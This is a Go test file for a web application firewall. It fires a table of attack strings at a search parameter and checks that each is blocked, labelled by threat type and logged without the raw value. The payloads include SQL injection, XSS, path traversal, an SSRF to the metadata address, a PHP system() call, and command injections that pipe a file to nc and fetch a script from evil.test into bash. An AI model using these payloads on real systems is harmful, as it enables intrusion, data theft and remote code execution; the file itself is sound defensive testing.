package main

import (
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
)

// dash25: the kind follows from all matches. dash14: an event names every rule that
// contributed, so that one look is enough to write the exceptions.
func TestThreatAndMatchedVars(t *testing.T) {
	waf, err := buildSiteWAF(site{Domain: crsTestHost, Mode: "block", Policy: "standard"}, "standard", "")
	if err != nil {
		t.Fatal(err)
	}
	for payload, want := range map[string]string{
		"1' OR '1'='1":                         "sql_injection",
		"' UNION SELECT a,b FROM users-- -":    "sql_injection",
		"1;SELECT pg_sleep(5)--":               "sql_injection",
		"admin' AND 1=1#":                      "sql_injection",
		"<script>alert(1)</script>":            "xss",
		"<img src=x onerror=alert(1)>":         "xss",
		"../../../../etc/passwd":               "lfi",
		"http://169.254.169.254/latest/":       "ssrf",
		"; cat /etc/hosts | nc 10.0.0.1 4444":  "rce",
		"$(curl http://evil.test/x.sh | bash)": "rce",
		"<?php system('id'); ?>":               "php",
	} {
		r := httptest.NewRequest("GET", "https://"+crsTestHost+"/cari?q="+url.QueryEscape(payload), nil)
		r.Header.Set("User-Agent", "Mozilla/5.0")
		r.Header.Set("Accept", "*/*")
		res := serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "threat")
		if !res.Blocked || res.Threat != want {
			t.Errorf("%s: %s by %s, want %s (%s)", payload, res.Threat, res.RuleID, want, res.MatchedVars)
		}
		if !strings.Contains(res.MatchedVars, res.RuleID+" ") || !strings.Contains(res.MatchedVars, "ARGS:q") {
			t.Errorf("%s: rule %s is missing in %q", payload, res.RuleID, res.MatchedVars)
		}
		if strings.Contains(res.MatchedVars, payload) {
			t.Errorf("a value stands in %q", res.MatchedVars)
		}
	}
	r := httptest.NewRequest("GET", "https://"+crsTestHost+"/cari?q="+url.QueryEscape("1' OR '1'='1"), nil)
	res := serveCoraza(waf, okOrigin(), httptest.NewRecorder(), r, "threat")
	if n := strings.Count(res.MatchedVars, ";") + 1; n < 3 {
		t.Errorf("only %d entries: %s", n, res.MatchedVars)
	}
}
